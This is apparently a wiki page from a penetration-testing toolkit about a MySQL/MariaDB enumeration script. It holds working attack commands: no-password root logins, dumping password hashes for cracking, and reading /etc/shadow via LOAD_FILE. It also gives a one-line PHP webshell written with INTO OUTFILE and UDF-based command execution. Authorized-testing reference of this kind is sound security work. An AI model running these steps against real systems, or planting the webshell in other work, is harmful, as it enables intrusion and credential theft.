---
service: mysql
title: MySQL / MariaDB
ports: 3306
aliases: mysqld, mariadb
---

# MySQL / MariaDB — quick wins

**When you see it:** 3306/tcp open and `mysql -h H -u root` connects without a
password → unauthenticated root, full database access, and potential OS-level
primitives via FILE privilege and UDF loading. The dispatcher also detects the
service by reading the raw Initial Handshake packet (protocol byte `0x0a`) —
this works on non-3306 ports and on MySQL 8.4 where `caching_sha2_password`
breaks the Nmap `mysql-info` NSE script.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the
> target — get sign-off before executing and clean up artefacts afterwards.

**Decision gate after triage:** the dispatcher does **not** auto-chain
authenticated recon from a no-password hit — authenticated recon requires
both `ENUM_USER` and `ENUM_PASS` to be nonempty. After any successful empty
or `root`/`admin`/`mysql` no-password login, re-run the gate query manually
(`SHOW GRANTS`, `@@secure_file_priv`, `@@local_infile`, `mysql.user`) before
picking a file-read, OUTFILE, UDF, or connector-client path.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-mysql.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-mysql.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `3306`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `database-client`
- `nmap`
- `nxc`

### Phase catalog

- **1 / discovery** — Connection/handshake probe
- **2 / enumeration** — Database exposure checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v17 real-daemon sweep (v0.36.17): confirmed LIVE-REAL-FINDING.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# Banner + empty-password check via nmap
nmap -sV -p3306 --script mysql-info,mysql-empty-password,mysql-variables H

# Anonymous / root login attempt
mysql -h H -u root --connect-timeout=5 -e "SELECT VERSION(), USER(), @@hostname;"
mysql -h H -u ""   --connect-timeout=5 -e "SELECT VERSION(), USER();"

# Gate check — governs OUTFILE, LOAD_FILE, and UDF paths
mysql -h H -u U -pP -e "SELECT @@secure_file_priv; SHOW GRANTS;"

# Dump user table (version-conditional column name)
mysql -h H -u U -pP -e \
  "SELECT user,host,plugin,authentication_string FROM mysql.user;"
# pre-5.7 MariaDB: column is 'Password' not 'authentication_string'
```

## Quick wins

### No-password login (empty, root, admin, mysql)
```sh
mysql -h H -u root --connect-timeout=5
mysql -h H -u ''   --connect-timeout=5
mysql -h H -u admin --connect-timeout=5
mysql -h H -u mysql --connect-timeout=5
```
*Why:* the dispatcher probes all four usernames with **no password supplied**
(not a default-password sweep — it does not try `root`/`root`, `admin`/`admin`
etc.). A hit means the account has `IDENTIFIED BY ''` or no auth entry at all,
not that a weak password was guessed. Instant full access when it lands.

### Dump password hashes for offline cracking
```sh
mysql -h H -u U -pP -e \
  "SELECT user,host,authentication_string FROM mysql.user WHERE authentication_string != '';"
# MariaDB / MySQL <5.7: column is 'Password'
```
*Why:* hashes are in `mysql_native_password` (`*HASH`) or `caching_sha2_password`
format; crack offline with hashcat mode 300 or 7401 respectively.

### FILE privilege — read arbitrary files
```sh
mysql -h H -u U -pP -e "SELECT LOAD_FILE('/etc/passwd');"
mysql -h H -u U -pP -e "SELECT LOAD_FILE('/etc/shadow');"  # root context only
```
*Why:* `LOAD_FILE()` reads any file readable by the MySQL process user.
Requires `FILE` privilege, and `@@secure_file_priv` must be an **empty
string** (unrestricted) or a directory that contains the file you want to
read. If `@@secure_file_priv` is **`NULL`**, server-side file I/O is
**disabled** — `LOAD_FILE`, `OUTFILE`, and `DUMPFILE` all return NULL or
errors regardless of grants. Stop pursuing file-based paths the moment you
see `secure_file_priv` = `NULL`.

### INTO OUTFILE — webshell write ✏️
```sh
mysql -h H -u U -pP -e \
  "SELECT '<?php system(\$_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/shell.php';"
# curl "http://H/shell.php?c=id"
```
*Why:* writes a PHP webshell when MySQL and a web server share the host.
`@@secure_file_priv` must be **empty** (unrestricted) or a directory that
contains the target webroot; if it is **`NULL`** the write silently fails
because server file I/O is disabled. The target path must not already
exist (OUTFILE won't overwrite).

### SSL bypass (older clients / MariaDB)
```sh
mysql -h H -u U -pP --ssl=0
```
*Why:* some older setups require SSL by default in the client config; `--ssl=0`
forces plaintext and avoids certificate errors blocking the session.

### UDF RCE via shared library ✏️
```sh
# 1. Confirm plugin_dir and that you can write to it
mysql -h H -u U -pP -e "SHOW VARIABLES LIKE 'plugin_dir';"

# 2. Upload lib_mysqludf_sys.so via INTO DUMPFILE (binary-safe OUTFILE variant)
#    (hex-encode the .so first: xxd -p lib_mysqludf_sys.so | tr -d '\n')
mysql -h H -u U -pP -e \
  "SELECT 0xHEX_OF_SO INTO DUMPFILE '/usr/lib/mysql/plugin/lib_mysqludf_sys.so';"

# 3. Register and call
mysql -h H -u U -pP -e \
  "CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_mysqludf_sys.so';
   SELECT sys_exec('id > /tmp/pwn.txt');"
```
*Why:* a registered UDF runs as the MySQL OS user. Requires `INSERT` on
`mysql.func`, `FILE` privilege, a writable `plugin_dir`, and
`@@secure_file_priv` = **empty string** (unrestricted) — if it is `NULL`
or confines writes to a directory that does not include `plugin_dir`,
the `INTO DUMPFILE` upload of the `.so` fails and the UDF cannot be
registered. Heavily restricted on modern hardened installs.

### local_infile — client-side arbitrary file read (CVE-2019-12086)
```sh
# Dispatcher collects @@local_infile automatically in auth_recon when
# ENUM_USER + ENUM_PASS are supplied. Operator check:
mysql -h H -u U -pP -e "SHOW VARIABLES LIKE 'local_infile';"
```
*Why:* when `local_infile = ON`, a malicious MySQL server can tell its
connecting client to read a local file and send the contents back
(`LOAD DATA LOCAL INFILE`). That is the CVE-2019-12086 territory: an
attacker-controlled server reads files off *clients* that connect to it.
Operator decision: `local_infile = ON` on a server you compromise lets
you harvest client-side files from any tool that connects (DBeaver,
mysqldump jobs, etc.); it is a lateral-movement signal, not a direct
RCE on the server itself.

## aranum helpers
- `aranumtoolkit/network/enum-mysql.sh` — produced this finding. Running
  order: (1) nmap NSE — `mysql-info,mysql-empty-password,mysql-users,`
  `mysql-databases,mysql-variables` hardcoded to port **3306** (does not
  honour operator-supplied `--port` for the NSE phase); (2) raw-socket
  Initial Handshake read — parses protocol byte `0x0a` and the
  NUL-terminated server-version string, honours the operator-supplied
  port, works on MySQL 8.4 `caching_sha2_password` where NSE fails;
  (3) no-password probes against `""`, `root`, `admin`, `mysql` (no
  default-password sweep); (4) `nxc`/`netexec` cred check (receives IPs
  without `:port`, uses nxc's default 3306); (5) authenticated recon —
  only runs when **both** `ENUM_USER` and `ENUM_PASS` are nonempty, and
  collects `secure_file_priv`, `local_infile`, user/host/plugin and
  `SHOW GRANTS`. No INSERT/UPDATE/DELETE/DROP — the `--write` CLI flag
  advertised in Capabilities below has no MySQL-specific branch and is
  effectively a no-op for this dispatcher.
- Required helpers for authenticated recon: `nxc` or `netexec`, plus the
  `mysql` client. These are not listed in the auto-synced External tools
  block below because that block reflects only the direct-invocation
  commands the dispatcher checks with `have`; nxc/netexec is resolved
  dynamically.
- No standalone exploit helper exists for MySQL; manual steps above apply.

## Gotchas
- `@@secure_file_priv` value semantics (easy to invert — many older write-ups
  do): empty string (`''`) = **unrestricted** file I/O; a directory path
  (e.g. `/var/lib/mysql-files/`) = file I/O **confined to that directory**,
  so the webshell and UDF paths die unless the web/plugin dir matches; and
  **`NULL`** = file I/O **disabled entirely**, both read and write. Modern
  distro packages ship with a directory (hardening); older or misconfigured
  installs ship empty (fully exploitable).
- MySQL 8.4 `caching_sha2_password` breaks `nmap --script mysql-info` and the
  other `mysql-*` NSE scripts — version detection falls back to the raw
  handshake probe. If NSE reports nothing but the handshake banner captures
  `MySQL 8.4.x`, that is NOT a dispatcher failure; it is an NSE limitation.
- `authentication_string` column name is MySQL 5.7+; MariaDB and older MySQL
  use `Password` — check `SELECT VERSION()` first.
- `--ssl=0` is ignored on MySQL 8 clients compiled with SSL mandatory; use
  `--ssl-mode=DISABLED` instead.
- UDF path requires `plugin_dir` to be writable by the MySQL OS user — modern
  distro packages `chown` it to root.
- MariaDB 10.4+ enforces unix_socket auth for root by default; remote root
  probes will fail even with no password configured.

## Sources
- HackTricks `3306-pentesting-mysql`; PayloadsAllTheThings MySQL injection /
  UDF section; GTFOBins mysql; Hackviser MySQL enumeration guide.

Without the `mysql` or `impacket-mssqlclient` CLI (or the `pymysql` Python module), the dispatcher skips the auth-probe leg with a missing-tool note and writes no credential artifact.

The server-greeting packet carries the server type (MySQL vs MariaDB vs Percona) and version — the dispatcher records this as a product fingerprint line, since the vendor platform dictates which auth bypasses apply.

<!-- rev10:capabilities:start -->
<!-- synced from enum-mysql.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--connect-timeout`
- `--output`
- `--password`
- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`host`, `mysql`, `nmap`, `python3`

### CVEs / KB references

- [CVE-2019-12086](https://nvd.nist.gov/vuln/detail/CVE-2019-12086)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-mysql.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `mysql:8`

**Wire-protocol surface:** mysql:8 serves MySQL on 3306/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `1.43s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

